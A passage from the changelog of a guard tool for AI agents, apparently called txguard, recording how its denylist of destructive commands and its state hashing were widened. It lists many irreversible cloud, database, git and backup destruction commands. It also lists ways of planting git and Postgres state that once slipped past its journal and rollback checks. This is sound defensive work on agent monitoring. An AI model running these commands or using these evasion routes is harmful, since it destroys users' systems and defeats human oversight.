inside a surviving pool, and one app user, plus read forms,
reversible disables, and dry runs.

- Corpus: 518/518 attacks blocked (13 new), 0/484 benign
  controls blocked (13 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.127 - 2026-12-20

The denylist covers edge and API-management destruction:
the load-balancer routing config, API gateway, CDN or
front-door profile, or accelerator itself, so public
traffic stops reaching every backend behind it with no undo
on the far side. AWS globalaccelerator delete-accelerator,
gcloud compute url-maps, backend-services, backend-buckets,
target proxies, and global-forwarding-rules delete, gcloud
api-gateway gateways, apis, and api-configs delete,
endpoints services delete, apigee environments delete, and
Azure cdn profile and endpoint, apim, network front-door
and traffic-manager profile, and afd profile and endpoint
delete all passed with no hit. They now trip
`infra_destroy`, matched on command position after
global-option stripping. Read forms stay allowed:
list, describe, show, and get, plus dry runs and one scoped
address or API inside a surviving gateway.

- Corpus: 505/505 attacks blocked (22 new), 0/471 benign
  controls blocked (23 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.126 - 2026-12-20

The denylist covers messaging and event namespace
destruction: the broker, namespace, domain, queue, or
trigger itself, with in-flight messages and every consumer
under it gone and no undo on the far side. AWS mq
delete-broker, scheduler delete-schedule and
delete-schedule-group, and pipes delete-pipe, gcloud tasks
queues delete, scheduler jobs delete, and eventarc triggers
delete, and Azure servicebus, eventhubs, eventgrid, relay,
and notification-hub namespace deletes (plus servicebus
queue/topic and eventhub deletes) and signalr and webpubsub
delete all passed with no hit. They now trip
`infra_destroy`, matched on command position after
global-option stripping. Read forms stay allowed:
list, describe, show, and get, plus dry runs.

- Corpus: 483/483 attacks blocked (21 new), 0/448 benign
  controls blocked (22 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.125 - 2026-12-20

The denylist covers org, account, and billing destruction:
deleting or leaving the organization, closing the account,
cancelling the subscription, or unlinking billing, so every
resource and guardrail under it goes with it. AWS
organizations delete, leave, remove-account, and
delete-organizational-unit, AWS account close, gcloud
organizations delete, billing projects unlink, and
resource-manager folders delete, and Azure management-group
delete, subscription cancel, and billing invoice section
delete all passed with no hit. They now trip
`infra_destroy`, matched on command position after
global-option stripping. Read forms and billing link stay
allowed: list, describe, show, and get, plus dry runs.

- Corpus: 462/462 attacks blocked (14 new), 0/426 benign
  controls blocked (18 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.124 - 2026-12-20

The denylist covers CI/CD control-plane destruction:
deleting the pipeline, build project, workflow, or GitOps
app itself, or disabling the workflow, so code ships with
no checks left running. AWS CodeBuild project, report
group, and webhook deletion, CodePipeline pipeline and
webhook deletion, CodeDeploy application and deployment
group deletion, CodeCommit repository deletion, gcloud
build trigger, Cloud Deploy delivery pipeline and target,
and source repository deletion, Azure Pipelines pipeline,
repo, and DevOps project deletion, GitHub workflow
disable, GitLab repo deletion, Jenkins job deletion, Argo
CD app and project deletion, and Flux uninstall plus
kustomization and git source deletion all passed with no
hit. They now trip `infra_destroy`, matched on command
position after global-option stripping, with global value
flags named for argocd, flux, and jenkins-cli. Read and
scoped forms stay allowed: list, get, show, view, and
describe, workflow enable, one workflow run, one Helm
release, and dry runs.

- Corpus: 448/448 attacks blocked (28 new), 0/408 benign
  controls blocked (29 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.123 - 2026-12-20

The denylist covers security-control destruction: deleting
the web ACL, firewall, protection, or security policy itself,
so the traffic it was filtering reaches the workload
unfiltered. AWS WAF and WAFv2 web ACL, IP set, and rule group
deletion, Shield protection and protection group deletion,
Network Firewall and firewall policy deletion, Firewall
Manager policy deletion, Route 53 Resolver firewall rule
group and Verified Access group deletion, network ACL
deletion, gcloud security policy, firewall policy, and
address group deletion, Azure WAF policy, firewall,
application-gateway and front-door WAF policy, and security
workspace setting deletion, and DigitalOcean, Hetzner,
Linode, and Vultr firewall deletion all passed with no hit.
They now trip `infra_destroy`, matched on command position
after global-option stripping. Read and scoped forms stay
allowed: list, get, show, and describe, one security group,
one network ACL entry, and one rule inside a security
policy. One earlier benign control, a single Hetzner
firewall delete, is reclassified as an attack under this
rule.

- Corpus: 420/420 attacks blocked (24 new), 0/379 benign
  controls blocked (19 new, 1 reclassified). 492 tests, bench
  unchanged 24/24, 0/60 benign.

## 0.21.122 - 2026-12-20

The denylist covers observability and audit destruction:
deleting or disabling the trail, detector, log group,
dashboard, or recorder itself, so the record of everything
after it is gone too. AWS CloudTrail trail and event data
store deletion and stop-logging, GuardDuty detector, log
group, CloudWatch dashboard and alarm deletion, Security Hub,
Inspector, and Macie disable, Config recorder deletion and
stop and delivery channel deletion, Detective graph and
Access Analyzer deletion, gcloud logging sink, bucket, and
log deletion and monitoring dashboard, alert policy, and
notification channel deletion, and Azure Log Analytics
workspace, Application Insights component, diagnostic
settings, and action group deletion all passed with no hit.
They now trip `infra_destroy`, matched on command position
after global-option stripping. Stopping audit logging counts:
the gap it leaves cannot be reconstructed. Read and scoped
forms stay allowed: describe, list, get, and show,
start-logging, one log stream, one subscription filter, one
canary, and one metric alert rule.

- Corpus: 396/396 attacks blocked (25 new), 0/361 benign
  controls blocked (28 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.121 - 2026-12-20

The denylist covers whole data, analytics, and ML platform
destruction: the search domain, catalog database, cluster,
endpoint, or workspace itself, including the managed database
engines the earlier data-store pass did not name. AWS
OpenSearch and Elasticsearch domain, EMR cluster termination,
Glue database, Athena work group with the recursive option,
Firehose delivery stream, SageMaker endpoint and domain,
MWAA environment, Neptune and DocumentDB cluster, Timestream
database, QLDB ledger, MemoryDB and DAX cluster, Keyspaces
keyspace, and QuickSight account subscription deletion,
gcloud Dataproc cluster, Composer environment, and Vertex AI
endpoint and model deletion, and Azure Search service,
Databricks and Synapse workspace, and Data Factory deletion
all passed with no hit. They now trip `infra_destroy`,
matched on command position after global-option stripping.
Read and scoped forms stay allowed: describe, list, get, and
show, one Glue table, an Athena work group deleted without
the recursive option, and a SageMaker endpoint config.

- Corpus: 371/371 attacks blocked (25 new), 0/333 benign
  controls blocked (25 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.120 - 2026-12-20

The denylist covers whole deployed-app, stack, and registry
destruction: the running app, function, service, stack, or
image/package registry itself, with no undo on the far side.
`cdk destroy` (including the npx form), `serverless`/`sls`/
`sst remove`, and `sam delete`, AWS Lambda function, ECS
cluster and service, ECR and ECR Public repository,
CodeArtifact domain and repository, Step Functions state
machine, EventBridge event bus, Amplify app, Elastic
Beanstalk application, and Lightsail instance deletion,
gcloud functions, Cloud Run service, Artifact Registry
repository, and App Engine service deletion, Azure
functionapp, webapp, container registry, and containerapp
deletion, DigitalOcean app and registry deletion, and
Firebase and Supabase function deletion all passed with no
hit. They now trip `infra_destroy`, matched on command
position after global-option stripping. Scoped and read
forms stay allowed: deploy, diff, synth, and build,
describe, list, and show, deleting one image or one event
rule, and a function's concurrency config.

- Corpus: 346/346 attacks blocked (33 new), 0/308 benign
  controls blocked (31 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.119 - 2026-12-20

The denylist covers whole-storage destruction: the bucket,
filesystem, volume, disk, snapshot, or backup vault the data
itself sits in, with no undo on the far side. AWS EFS and FSx
file-system deletion, Backup vault deletion, and EC2 volume
and snapshot deletion, gcloud storage bucket deletion and
recursive bucket-root removal, compute disk and snapshot
deletion, and Filestore instance deletion, Azure storage
account, container, and share deletion plus disk and
snapshot deletion, DigitalOcean volume and snapshot
deletion, Hetzner volume deletion, OpenStack volume and
volume-snapshot deletion, Linode volume deletion, Vultr
block-storage deletion, Docker and Podman volume removal,
and local `zfs destroy` of a dataset plus `lvremove` and
`vgremove` all passed with no hit. They now trip
`infra_destroy`, matched on command position after
global-option stripping. Scoped forms stay allowed: deleting
one object or blob, detaching a volume, destroying one named
ZFS snapshot, and read forms.

- Corpus: 313/313 attacks blocked (27 new), 0/277 benign
  controls blocked (27 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.118 - 2026-12-20

The denylist covers whole-network, DNS, and edge
destruction: the zone, VPC, load balancer, API,
distribution, or tunnel every workload is reached through,
with no undo on the far side. AWS Route 53 hosted-zone and
domain deletion, EC2 `delete-vpc`, CloudFront distribution
deletion, API Gateway REST and HTTP API deletion, and
classic and v2 load-balancer deletion, gcloud managed-zone,
network, and forwarding-rule deletion, Azure vnet, DNS
zone, and application-gateway deletion, DigitalOcean domain
and load-balancer deletion, Hetzner network and
load-balancer deletion, OpenStack network deletion, Linode
domain and NodeBalancer deletion, Vultr DNS domain and
load-balancer deletion, and Cloudflare tunnel deletion all
passed with no hit. They now trip `infra_destroy`, matched
on command position after global-option stripping. Scoped
forms stay allowed: deleting one record, subnet, security
group, listener, or firewall rule, and read forms.

- Corpus: 286/286 attacks blocked (25 new), 0/250 benign
  controls blocked (25 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.117 - 2026-12-20

The denylist covers whole-identity destruction: the
principal, pool, realm, or account itself, where every
credential under it stops working with no undo on the far
side. AWS IAM `delete-user` and `delete-role`, SAML and
OIDC identity-provider deletion, Organizations
`close-account`, Cognito user-pool and identity-pool
deletion, ACM certificate deletion, gcloud service-account
and workload-identity-pool deletion, compute SSL
certificate deletion, Entra user/service-principal/app/
group deletion, Vault `auth disable`, certbot certificate
deletion, and Keycloak realm deletion all passed with no
hit. They now trip `infra_destroy`, matched on command
position after global-option stripping, with global value
flags named for certbot and kcadm so a leading
`--config-dir` or `--server` cannot hide the subcommand.
Scoped credential rotation stays allowed: deleting one
access key or one service-account key while the principal
lives is the normal rotation path, as are read forms and
reversible disables.

- Corpus: 261/261 attacks blocked (19 new), 0/225 benign
  controls blocked (20 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.116 - 2026-12-20

The denylist covers irreversible key and secret destruction:
the key material or secret store itself, where everything
encrypted under it or held in it is gone with no undo on the
far side. AWS KMS `schedule-key-deletion` and
`delete-imported-key-material`, a Secrets Manager
`delete-secret` with `--force-delete-without-recovery`,
gcloud KMS key and key-version destroy, gcloud secret and
secret-version deletion, Azure Key Vault purge (vault,
secret, key, and certificate), Vault `kv metadata delete`,
`kv destroy`, and `secrets disable`, 1Password whole-vault
deletion, Bitwarden `purge` and permanent item deletion,
Doppler project deletion, GPG secret-key deletion, and a
recursive `pass rm` all passed with no hit. They now trip
`infra_destroy`, matched on command position after
global-option stripping, with global value flags named for
vault, op, bw, and doppler so a leading `-address`,
`--account`, or `--token` cannot hide the subcommand.
Soft-delete and scoped forms stay allowed: a Secrets Manager
delete inside its recovery window, a Key Vault delete before
purge, a Vault `kv delete` (which undeletes), a single item
delete that lands in trash, public-key deletion, and read
forms.

- Corpus: 242/242 attacks blocked (21 new), 0/205 benign
  controls blocked (24 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.115 - 2026-12-20

The denylist covers whole managed data-store deletion: the
table, queue, topic, stream, dataset, or database itself
through the provider CLI, with no undo on the far side.
DynamoDB `delete-table`, ElastiCache replication-group and
cache-cluster deletion, Redshift `delete-cluster`, SQS
`purge-queue`/`delete-queue`, SNS `delete-topic`, Kinesis
`delete-stream`, MSK `delete-cluster`, Pub/Sub topic,
Firestore/Bigtable/Spanner instance, and Memorystore Redis
deletion, BigQuery `bq rm` on a dataset or table, Azure SQL
server, Cosmos DB, and Redis deletion, Turso `db destroy`,
Neon `projects delete`, PlanetScale `database delete`,
`kafka-topics --delete`, and RabbitMQ vhost/queue deletion
all passed with no hit. They now trip `infra_destroy`,
matched on command position after global-option stripping,
with global value flags named for bq, turso, neonctl, and
pscale so a leading `--project_id`, `--org-id`, or `--org`
cannot hide the subcommand. Read and scoped forms stay
allowed: describe/list/show/get, a Pub/Sub subscription
delete (one consumer, not the topic), and topic listing.

- Corpus: 221/221 attacks blocked (21 new), 0/181 benign
  controls blocked (20 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.114 - 2026-12-20

The denylist covers recovery destruction: deleting the undo
path itself. A whole-tree `git clean -fdx` (every untracked
and ignored file, local env files included), `git stash
clear`, `git reflog expire --expire=now`, `git gc
--prune=now`, history rewrites (`filter-repo`,
`filter-branch`), and backup deletion (`restic forget
--prune`/`prune`, `borg prune`/`delete`, `velero backup
delete`, `heroku pg:backups:destroy`, `kopia snapshot delete
--all`, `rclone purge`) all passed with no hit. They now
trip `infra_destroy`, matched on command position after
global-option stripping, with global value flags named for
restic, velero, and kopia so a leading `-r`, `--namespace`,
or `--config-file` cannot hide the subcommand. Scoped and
read forms stay allowed: `git clean -n`, clean with a
pathspec, stash list/pop, plain `git gc`, a prune horizon
that is not now, `filter-repo --analyze`, snapshot listing,
and dry runs.

- Corpus: 200/200 attacks blocked (17 new), 0/161 benign
  controls blocked (17 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.113 - 2026-12-20

The infrastructure-destroy denylist covers whole-database
reset and drop through the framework and provider CLIs an
agent reaches for instead of raw SQL. `heroku pg:reset`,
`rails db:drop`/`db:reset`/`db:schema:load` (also through
`bin/rails`, `bundle exec`, and `rake`), `prisma migrate
reset` (also through `npx`), `supabase db reset --linked`,
`mysqladmin drop`, `django-admin flush` and `python
manage.py flush`, `alembic downgrade base`, `flask db
downgrade base`, and `cockroach sql` carrying a DROP all
passed with no hit. They now trip `infra_destroy` (the
cockroach form trips `sql_drop`), matched on command
position after global-option stripping. Migrate, status,
info, check, and upgrade forms stay allowed, as do a
one-step `alembic downgrade -1` and `manage.py sqlflush`,
which only prints the SQL.

- Corpus: 183/183 attacks blocked (16 new), 0/144 benign
  controls blocked (16 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.112 - 2026-12-20

The infrastructure-destroy denylist covers whole-cluster,
whole-stack, and whole-server deletion. `eksctl delete
cluster`, `kind delete cluster`, `minikube delete`, `k3d
cluster delete`, GKE/AKS/EKS cluster deletion, CloudFormation
`delete-stack`, droplet/server/instance deletion on
DigitalOcean, Hetzner, OpenStack, Linode, and Vultr, plus
`pulumi stack rm` and `terraform workspace delete` (the
state every resource is tracked in) passed with no hit.
They now trip `infra_destroy`, matched on command position
after global-option stripping, with global value flags named
for the new tools so `--context prod` or `--region` cannot
hide the subcommand. The list/show/describe/status forms of
every tool stay allowed, as do `pulumi stack ls` and
`terraform workspace list`.

- Corpus: 167/167 attacks blocked (15 new), 0/128 benign
  controls blocked (15 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.111 - 2026-12-20

The infrastructure-destroy denylist covers whole-app and
whole-repo removal. `gh repo delete`, `helm uninstall`,
`fly apps destroy`, `heroku apps:destroy`, `vercel remove`,
`netlify sites:delete`, and whole-package `npm unpublish`
passed with no hit, as did kubectl pv/pvc/crd deletes (the
data itself, and a cluster-wide cascade), bulk S3
`delete-objects`, GCP SQL/compute instance deletion, and
Azure VM deletion. They now trip `infra_destroy`. Scoped
work stays allowed: a single pod delete, a single object-key
delete, a single package-version unpublish, helm
`--dry-run`, and the list/view/info forms of every platform.

- Corpus: 152/152 attacks blocked (15 new), 0/113 benign
  controls blocked (15 new). 492 tests, bench unchanged
  24/24, 0/60 benign.

## 0.21.110 - 2026-12-20

The shell denylist covers infrastructure destroy. Whole-stack
forms an agent reaches for passed with no hit: terraform, tofu,
and pulumi destroy (including `terraform apply -destroy` and a
`-chdir` global option), kubectl namespace and `--all` deletes,
recursive S3/GCS bucket deletes and bucket removal, EC2 instance
termination, RDS instance/cluster deletion, GCP project and
Azure resource-group deletion, docker volume prune and
`system prune --volumes`, dropdb, redis FLUSHALL/FLUSHDB, and
mongo dropDatabase. They now trip `infra_destroy`, matched on
command position after global-option stripping like the rest of
the denylist. Scoped work stays allowed: a single pod delete, a
single object-key delete, terraform plan (even `plan -destroy`,
which only plans), dry-run forms, and plain `docker system
prune` without `--volumes`.

- Corpus: 137/137 attacks blocked (22 new), 0/98 benign controls
  blocked (20 new). 492 tests, bench unchanged 24/24, 0/60
  benign.

## 0.21.109 - 2026-12-20

The git control surface covers the operation pseudo-refs.
A planted `.git/MERGE_HEAD` turns the user's next innocent
commit into a merge commit with the planted parent
(verified live); `CHERRY_PICK_HEAD` / `REVERT_HEAD` /
`REBASE_HEAD` name what `--continue` concludes, `MERGE_MODE`
/ `MERGE_RR` steer that merge, `FETCH_HEAD` and `ORIG_HEAD`
are what `git merge FETCH_HEAD` and
`git reset --hard ORIG_HEAD` resolve to, and `BISECT_START`
/ `BISECT_LOG` decide where `git bisect reset` lands. All
of it planted with the hook journal recording zero changes
and Guard `state_hash` byte-identical. The ten files now
join config, hooks, and the quiet info files in the shared
control surface, for the root repo and submodule gitdirs
alike, on both the hook recorder and Guard `state_hash` /
concurrent manifest. `HEAD`, ordinary refs, and the `*_MSG`
files stay out: they churn on every checkout, commit, and
fetch.

- 492 tests (2 new: the ten pseudo-refs recorded by the
  hook journal and undone; a concurrent MERGE_HEAD /
  ORIG_HEAD plant during a Guard transaction preserved and
  reported as a conflict). Bench unchanged 24/24, 0/60
  benign.

## 0.21.108 - 2026-12-20

The git control surface covers in-progress operation state.
A planted `.git/rebase-merge/git-rebase-todo` exec line is
run by git through the shell on the user's next
`rebase --continue`, planted `.git/rebase-apply/` patches
apply on `am --continue`, and a planted
`.git/sequencer/todo` decides what `cherry-pick --continue`
picks; all three planted with the hook journal recording
zero changes and Guard `state_hash` byte-identical. The
three state directories now join config, hooks, and the
quiet info files in the shared control surface, for the
root repo and submodule gitdirs alike, on both the hook
recorder and Guard `state_hash` / concurrent manifest. A
symlinked state directory is recorded as a link only.

- 490 tests (2 new: rebase-merge/rebase-apply/sequencer
  state recorded by the hook journal and undone; a
  concurrent git-rebase-todo plant during a Guard
  transaction preserved and reported as a conflict).

## 0.21.107 - 2026-12-20

The git control surface covers the rerere cache. A recorded
resolution in `.git/rr-cache/<id>/postimage` is replayed by
git into a future merge of the same conflict, silently
choosing that text when rerere is enabled; verified live, a
second merge of the same conflict resolved itself from the
cache. A planted postimage therefore decides how a future
conflict resolves, and it planted with Guard `state_hash`
byte-identical. The cache now joins config, hooks, and the
quiet info files in the shared control surface, for the root
repo and submodule gitdirs alike, on both the hook recorder
and Guard `state_hash` / concurrent manifest. A symlinked
`rr-cache/` or entry directory is recorded as a link only.

- 488 tests (2 new: rerere preimage/postimage recorded by
  the hook journal and undone; a concurrent postimage plant
  during a Guard transaction preserved and reported as a
  conflict).

## 0.21.106 - 2026-12-20

The git control surface covers the history-rewriting files.
A loose `refs/replace/*` entry substitutes one object for
another everywhere git looks, so HEAD can show an older tree
than the branch names; `shallow` truncates history at a planted
boundary and `info/grafts` is its legacy form. Verified live:
all three planted inside a workspace with Guard `state_hash`
byte-identical, and the replace ref changed what `git log` and
`git show HEAD:` returned. They now join config, hooks, and
the quiet info files in the shared control surface, for the
root repo and submodule gitdirs alike, on both the hook
recorder and Guard `state_hash` / concurrent manifest. A
symlinked `refs/` or `refs/replace/` is recorded as a link
only. Ordinary refs stay out, as before: they churn on every
commit and fetch, and a replace ref packed into `packed-refs`
churns with them, so only loose replace refs are covered.

- 486 tests (2 new: replace ref, shallow, and grafts recorded
  by the hook journal and undone; a concurrent replace-ref
  plant during a Guard transaction preserved and reported as
  a conflict).

## 0.21.105 - 2026-12-20

The git control surface covers the quiet files too.
`info/exclude` can hide a planted file from `git status`,
`info/sparse-checkout` decides what the working tree shows, and
`objects/info/alternates` (plus `http-alternates`) redirects
object lookup to a store the user never chose. None of them
churns on ordinary git commands, but none was journaled: all
three could be planted inside a shell tool or a Guard
transaction and pass as no change, hash-identical. They now
join config, hooks, and attributes in the shared control
surface, for the root repo and submodule gitdirs alike, on
both the hook recorder and Guard `state_hash` / concurrent
manifest. A symlinked `objects/` or `objects/info/` is
recorded as a link only, never followed outside the workspace.
Objects, refs, and the index stay out, as before.

- 484 tests (2 new: exclude, sparse-checkout, and alternates
  recorded by the hook journal and undone; a concurrent
  alternates plant during a Guard transaction preserved and
  reported as a conflict).

## 0.21.104 - 2026-12-20

Guard sees the `.git` control surface. The hook journal already
covered `.git/config`, `config.worktree`, `hooks/*`,
`info/attributes`, and the same surface of submodule gitdirs,
but Guard `state_hash` and the concurrent-change manifest
excluded every path under `.git`, so a planted hook or a
`core.hooksPath` line during a Guard transaction hash-matched
and passed as no concurrent change. Guard now includes exactly
that control surface (plus a `.git` pointer file or symlinked
`.git` as an entry of its own), while objects, refs, and the
index stay out: they churn on ordinary git commands, and the
git-backend journal writes blob objects there, so hashing them
would make a perfect rollback report a mismatch. A concurrent
planted hook or config change is preserved and named as a
conflict, never silently reversed.

- 482 tests (4 new: control surface changes `state_hash` while
  objects/refs churn does not, concurrent planted hook preserved
  and reported, `.git` pointer retarget changes the hash,
  concurrent git-backend config change preserved and reported
  while blob-object writes stay hash-neutral).

## 0.21.103 - 2026-12-20

The workspace root is journaled state. Directories were
entries, but the root itself was not: `chmod 777 .` (or an
xattr, owner, or inode-flag change on the root) recorded zero
changes in the hook journal and left a Guard rollback
hash-identical, while handing every file inside to whoever
the new mode admits. The root is now a directory entry in
the hook manifest (first, so truncation still covers it) and
in target-mode ancestor journaling, and in Guard `state_hash`
and the concurrent-change manifest. Undo restores the root's
mode, xattrs, owner, and flags like any directory; a human
chmod of the root after the agent's is a conflict, preserved.
Root mtime stays out, like any directory's: contents churn it.

- 478 tests (6 new: root chmod and root xattr recorded and
  undone in manifest mode, human root chmod after the agent
  is a conflict, target mode journals the root, root chmod
  changes `state_hash`, concurrent root chmod in a Guard
  transaction is preserved and reported).

## 0.21.102 - 2026-12-20

SQLite persistent storage settings are hashed state. Journal
mode, page size, text encoding, and auto-vacuum mode were
excluded as "how the file is stored", so flipping a database
to WAL outside the adapter (a different durability and
concurrency contract, recorded in the file header), or
landing a new page size or auto-vacuum mode by VACUUM, left
canonical() byte-identical and rollback reported
hash-identical over a changed file. All four now join the
header state in the main and ATTACHed databases; an outside
change is preserved and reported as a hash mismatch, never
silently reversed. The pager caches journal mode, page size,
and auto-vacuum per connection and only notices an outside
change after a read, so the header read touches the schema
first instead of trusting the connection's cached values.
Per-connection pragmas (synchronous, cache size,
secure_delete) are session state and stay unhashed, as does
freelist compaction from a bare VACUUM.

- 472 tests (2 new: page-size and auto-vacuum change by
  VACUUM and a WAL flip each report a mismatch with rows
  undone and the setting preserved, encoding captured for
  UTF-8 and UTF-16le databases; an attached database flipped
  to WAL reports a mismatch).

## 0.21.101 - 2026-12-20

SQLite AUTOINCREMENT counters are hashed state and rollback
rewinds them. sqlite_sequence was excluded from snapshots and
hashing, so an agent insert consumed an id that rollback never
gave back (future ids skipped a value under a hash-identical
report), and rewriting the counter directly, arming id reuse
or exhaustion, was invisible to canonical() entirely. The
counter for every table, duplicate tampered rows included, now
joins canonical() in the main and ATTACHed databases. The
Guard snapshots the counter beside the rows of every touched
table and rollback restores it after the rows, including when
the agent inserted and deleted its own row and when a drop
destroyed the counter row. A counter moved after the agent's
after-image is a concurrent edit: preserved, named as a
sequence conflict, overwritten only by force=True. Rewinding
below the largest live id cannot collide, since SQLite
assigns max(counter, max rowid) + 1.

- 470 tests (2 new: counter rewound after insert, insert plus
  own delete, and drop, with the counter ahead of the largest
  live id; direct counter tamper changes canonical() and a
  concurrent human insert preserves row and counter with a
  named sequence conflict).

## 0.21.100 - 2026-12-20

Postgres large-object state joins the canonical hash. A
large object holds data in no schema at all, so creating
one, rewriting its bytes with lo_put, commenting on it,
granting SELECT on it, or unlinking it touched no table
and left canonical() unchanged: a rollback could report
hash-identical with the payload tampered or gone. Oid,
owner, comment, grants, and a content digest and length
are now captured via _database_objects(). Identity is the
oid other rows reference, so a same-bytes replacement
under a fresh oid is a mismatch. The digest is taken only
when the connecting role may read the object (superuser,
owner membership, or a SELECT grant) and is NULL
otherwise, since direct pg_largeobject reads are
superuser-only and lo_get enforces the object's own ACL;
an unreadable object's owner, comment, and grants still
hash. Reported as a hash mismatch, never reversed: the
adapter does not own large objects.

- 468 tests (2 new: shim large-object rollback mismatch
  with grant collapse, masked digest, and fresh-oid
  replacement; live Postgres large object create, lo_put
  tamper, comment, grant, and unlink hashed, returning to
  the starting hash).

## 0.21.99 - 2026-12-20

Postgres operator, text search, and conversion state joins
the canonical hash. Operators, operator families and classes
with their member operators and support functions, text
search dictionaries, configurations and their token
mappings, parsers, and templates, and encoding conversions
define how values compare, search, and convert, and casts,
transforms, procedural languages, and access methods have
no namespace of their own: creating, altering, granting on,
or dropping any of them left canonical() unchanged, so an
implicit cast, a trusted language handed to a role, or a
redefined index ordering passed as identical. Definitions,
owners, comments, family members, configuration mappings,
and language grants are now captured; extension-member
objects stay excluded, arriving and leaving with their
extension. This DDL is reported as a hash mismatch, never
reversed: the adapter does not own it.

- 466 tests (2 new: shim operator/search/conversion rollback
  mismatch with language-grant collapse, live Postgres
  operator, family, class, cast, dictionary, configuration,
  conversion, language, grant, and access method create,
  alter, and drop hashed, returning to the starting hash;
  a transform needs C functions to create, so it is covered
  on the shim only).

## 0.21.98 - 2026-12-20

Postgres foreign and replication state joins the canonical
hash. Only a publication's table membership was captured, so
repointing a foreign server at another host, handing a user
mapping a new remote identity, granting USAGE on a foreign
server, creating an empty publication or narrowing its
publish set, and creating or repointing a subscription all
left canonical() unchanged. Foreign data wrappers
(handler/validator identity, owner), foreign servers
(wrapper, type, version, owner), user mappings, publication
definitions (all-tables/all-sequences flags, publish set,
via-root), subscriptions (enabled state, publication list,
slot, replication options), and wrapper/server grants are
now captured. Option lists and subscription connection
strings join only as digests, since they can carry
passwords. This DDL is reported as a hash mismatch, never
reversed: the adapter does not own it.

- 464 tests (2 new: shim foreign/replication rollback
  mismatch with grantor collapse, live Postgres wrapper,
  server, mapping, grant, publication, and subscription
  create, alter, and drop hashed, with option passwords
  verified absent from the canonical string).

## 0.21.97 - 2026-12-20

Postgres extensions and event triggers join the canonical
hash. Extension-member objects are excluded from the schema
hash, so until the extension itself was captured, CREATE
EXTENSION, ALTER EXTENSION ... UPDATE / SET SCHEMA, and DROP
EXTENSION left canonical() unchanged while installing or
removing whole function and type families. An event trigger's
function already hashed as a routine, but the binding did
not: creating a trigger that runs on every DDL command,
disabling one, or dropping it outright was invisible.
Extension name, version, relocatability, target schema,
owner, comment, and config tables are now captured, as are
event trigger event, function identity, enabled state, tags,
owner, and comment. This DDL is reported as a hash mismatch,
never reversed: the adapter does not own it.

- 462 tests (2 new: shim event-trigger disable rollback
  mismatch, live Postgres extension and event trigger create,
  disable, comment, and drop hashed).

## 0.21.96 - 2026-12-20

Postgres sequences, types, and collations join the canonical
hash. Only sequences tied to a table column were captured, in
that table's metadata, so creating, altering, granting on, or
dropping a standalone sequence left canonical() unchanged, as
did an enum gaining a value, a domain gaining a default or
constraint, a composite, range, or base type, and a collation.
Sequence definitions (position excluded, as with owned
sequences), type definitions including enum labels, domain
base, default, and constraints, composite attributes, range
subtype and operator class, and base-type I/O functions,
collation provider, locale, and determinism, and owners,
comments, and grants for all of them are now captured, grants
collapsed to the effective privilege per grantee as table
grants are. Table, view, and sequence rowtypes, auto-created
array types, and extension-member objects are excluded. This
DDL is reported as a hash mismatch, never reversed: the
adapter does not own it.

- 460 tests (2 new: shim enum-value rollback mismatch with
  grantor collapse, live Postgres sequence, enum, domain,
  composite, and collation create, alter, grant, and drop
  hashed).

## 0.21.95 - 2026-12-20

Postgres views and routines join the canonical hash.
table_names() lists base and foreign tables only, so
replacing a view's query, flipping a function to SECURITY
DEFINER, creating a materialized view, or dropping a view
or function outright left canonical() unchanged while
rollback claimed identical. View and materialized-view
definitions, columns, options, tablespace, owners, and
comments, and routine signatures (argument defaults
included), bodies, language, volatility, security-definer
and related flags, configuration, owners, and comments are
now captured, grants collapsed to the effective privilege
per grantee as table grants are. Extension-member objects
are excluded. View and routine DDL is reported as a hash
mismatch, never reversed: the adapter does not own it.

- 458 tests (2 new: shim view replace rollback mismatch
  with grantor collapse, live Postgres view replace,
  SECURITY DEFINER function replace, materialized view,
  grants, and drop hashed).

## 0.21.94 - 2026-12-20

Postgres database state joins the canonical hash. A GRANT
CONNECT, CREATE ON DATABASE and an ALTER DATABASE ... SET
search_path touch no table or schema, so canonical() over
those alone called the database identical with access handed
out to the whole database and every future session in it
retuned. Owner, comment, database grants, settings
(database-wide and per-role in this database), connection
limit, and the allow-connections / template flags are now
captured, grants collapsed to the effective privilege per
grantee as schema grants are. Database DDL is reported as a
hash mismatch, never reversed: the adapter does not own it.
Database comments read through shobj_description, since
pg_database is a shared catalog and obj_description reads
NULL for it.

- 456 tests (2 new: shim database grant + setting rollback
  mismatch with grantor collapse, live Postgres database
  grant, settings, comment, and connection limit hashed).

## 0.21.93 - 2026-12-19

Postgres schema state joins the canonical hash. A GRANT USAGE,
CREATE ON SCHEMA and an ALTER DEFAULT PRIVILEGES GRANT SELECT
ON TABLES touch no existing table, so canonical() over tables
alone called the database identical with access handed out to
the whole schema and to every future table created in it.
Owner, comment, schema grants, and default privileges
(schema-scoped and global, since global ones apply to objects
created in this schema too) are now captured, grants collapsed
to the effective privilege per grantee as table grants are.
Schema DDL is reported as a hash mismatch, never reversed: the
adapter does not own it.

- 454 tests (2 new: shim schema grant + default privilege
  rollback mismatch with grantor collapse, live Postgres
  schema grant, default privileges, and comment hashed).

## 0.21.92 - 2026-12-19

Device nodes record their major/minor numbers. A char or block
device was journaled by kind only, so swapping one device for
another at the same mode (/dev/null 1:3 for /dev/zero 1:5) was
hash-identical on every surface that compares the special-file
record: hook journal, Guard memory and git backends, state hash,
and the concurrent manifest. The record now carries
char-device:MAJOR:MINOR / block-device:MAJOR:MINOR, so a swapped
device reports as a mismatch or a named conflict. Recreating a
device node still needs privilege txguard does not assume, so
undo names it a conflict instead of claiming success, as before.
Legacy journal entries with a kind-only device record no longer
match a live device exactly and are named, never clean.

